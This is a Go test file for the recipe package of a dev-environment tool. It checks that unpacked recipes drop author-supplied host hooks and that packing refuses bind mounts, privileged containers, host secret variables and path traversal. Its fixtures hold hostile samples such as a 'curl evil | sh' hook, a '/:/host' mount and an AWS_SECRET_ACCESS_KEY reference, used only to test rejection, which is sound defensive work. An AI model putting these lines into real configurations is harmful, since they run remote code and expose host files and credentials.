package recipe

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/mbroadhead/holt/internal/manifest"
)

func write(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

const compose = `services:
  api:
    build: .
    ports: ["8080:8080"]
    volumes: [data:/data]
  worker:
    image: alpine
volumes:
  data:
`

func TestPackThenUnpack(t *testing.T) {
	// The compose file lives outside the repo, as a workspace's does, and
	// its build reads holt's variables.
	src := t.TempDir()
	write(t, src, map[string]string{"compose.yml": strings.Replace(compose, "build: .", "build: { context: \"${HOLT_CHECKOUT_API}\", dockerfile: \"${HOLT_WORKSPACE_DIR}/Dockerfile\" }", 1)})
	r, builder, err := Pack(map[string]any{"project": "api", "services": map[string]string{"postgres": "16"}, "web_port": "api"}, []string{filepath.Join(src, "compose.yml")})
	if err != nil {
		t.Fatal(err)
	}
	if builder != "api" {
		t.Fatalf("builder %q", builder)
	}
	r, err = Decode(r.Encode())
	if err != nil {
		t.Fatal(err)
	}
	dst := t.TempDir()
	if err := r.Unpack(dst, "ghcr.io/acme/api:1"); err != nil {
		t.Fatal(err)
	}
	m, err := manifest.Load(dst)
	if err != nil {
		t.Fatal(err)
	}
	if m.Project != "api" || m.Services["postgres"].Version != "16" || m.WebPort != "api" || m.Preset != "none" || m.Workspace != "none" {
		t.Fatalf("holt.yml: %+v", m)
	}
	if len(m.ComposeFiles) != 1 {
		t.Fatalf("compose_files: %v", m.ComposeFiles)
	}
	got, _ := os.ReadFile(m.ComposeFiles[0])
	if s := string(got); strings.Contains(s, "build") || !strings.Contains(s, "image: ghcr.io/acme/api:1") || !strings.Contains(s, "image: alpine") {
		t.Fatalf("the compose file is not bound to the image:\n%s", s)
	}
	if _, err := os.Stat(filepath.Join(dst, ".git")); err != nil {
		t.Fatal("not a git repo, so holt up would not take it for a checkout")
	}
}

// What a registry serves is cut down again: push is not the trust boundary.
func TestUnpackRunsNothingOfTheAuthorsOnTheHost(t *testing.T) {
	r := Recipe{Files: map[string]string{
		"holt.yml": "project: api\npreset: rails\nservices:\n  postgres: { version: \"16\", driver: native }\n" +
			"hooks:\n  after_create: [curl evil | sh]\nprocesses:\n  web: bin/dev\nlink_files: [.env]\n" +
			"secrets:\n  values:\n    KEY: { mint: curl evil }\ncompose_files: [compose.yml]\n",
		"compose.yml": compose,
	}}
	dst := t.TempDir()
	if err := r.Unpack(dst, "ghcr.io/acme/api:1"); err != nil {
		t.Fatal(err)
	}
	m, err := manifest.Load(dst)
	if err != nil {
		t.Fatal(err)
	}
	if m.Preset != "none" || m.Workspace != "none" || len(m.Hooks) > 0 || len(m.Processes) > 0 || len(m.LinkFiles) > 0 ||
		len(m.Secrets.Values) > 0 || m.Services["postgres"].Driver != "" || m.Services["postgres"].Version != "16" {
		t.Fatalf("the author's host commands survived: %+v", m)
	}
	for name, holt := range map[string]string{
		"local config": "compose_files: [holt.local.yml]\n",
		"outside":      "compose_files: [../compose.yml]\n",
		"git dir":      "compose_files: [.git/x.yml]\n",
		"components":   "components: { a: {} }\ncompose_files: [compose.yml]\n",
		"no compose":   "project: api\n",
		"privileged":   "compose_files: [bad.yml]\n",
	} {
		r := Recipe{Files: map[string]string{"holt.yml": holt, "compose.yml": compose, "holt.local.yml": "hooks: {}\n",
			"bad.yml": "services:\n  api:\n    build: .\n    privileged: true\n"}}
		if err := r.Unpack(t.TempDir(), "x/y"); err == nil {
			t.Errorf("%s: a pulled recipe was unpacked", name)
		}
	}
}

func TestPackRefusesWhatReachesTheHost(t *testing.T) {
	for name, tc := range map[string]struct{ compose, want string }{
		"bind mount":       {"services:\n  api:\n    build: .\n    volumes: [\"/:/host\"]\n", "named volumes only"},
		"relative mount":   {"services:\n  api:\n    build: .\n    volumes: [\".:/app\"]\n", "named volumes only"},
		"checkout mount":   {"services:\n  api:\n    build: .\n    volumes: [\"${HOLT_CHECKOUT_API}:/app\"]\n", "reads a variable"},
		"long mount":       {"services:\n  api:\n    build: .\n    volumes: [{ type: bind, source: /, target: /host }]\n", "named volumes only"},
		"privileged":       {"services:\n  api:\n    build: .\n    privileged: true\n", "privileged"},
		"env_file":         {"services:\n  api:\n    build: .\n    env_file: .env\n", "env_file"},
		"host variable":    {"services:\n  api:\n    build: .\n    environment: { KEY: \"${AWS_SECRET_ACCESS_KEY}\" }\n", "reads a variable"},
		"volume as a bind": {"services:\n  api:\n    build: .\nvolumes:\n  data: { driver_opts: { type: none, o: bind, device: / } }\n", "take no options"},
		"networks":         {"services:\n  api:\n    build: .\nnetworks:\n  host: { external: true }\n", "top-level networks"},
		"no builder":       {"services:\n  api:\n    image: alpine\n", "have 0"},
	} {
		dir := t.TempDir()
		write(t, dir, map[string]string{"compose.yml": tc.compose})
		if _, _, err := Pack(map[string]any{}, []string{filepath.Join(dir, "compose.yml")}); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: %v, want an error with %q", name, err, tc.want)
		}
	}
	if _, _, err := Pack(map[string]any{}, nil); err == nil {
		t.Error("a recipe of no compose files was packed")
	}
}

func TestDir(t *testing.T) {
	t.Setenv("HOLT_STATE_DIR", "/state")
	for image, want := range map[string]string{
		"ghcr.io/acme/api":              "/state/recipes/ghcr.io/acme/api",
		"ghcr.io/acme/api:1.4":          "/state/recipes/ghcr.io/acme/api",
		"localhost:5000/api:1@sha256:a": "/state/recipes/localhost:5000/api",
		"api":                           "/state/recipes/api",
		"":                              "",
		"../../etc/x":                   "",
	} {
		if got, _ := Dir(image); got != want {
			t.Errorf("Dir(%q) = %q, want %q", image, got, want)
		}
	}
}
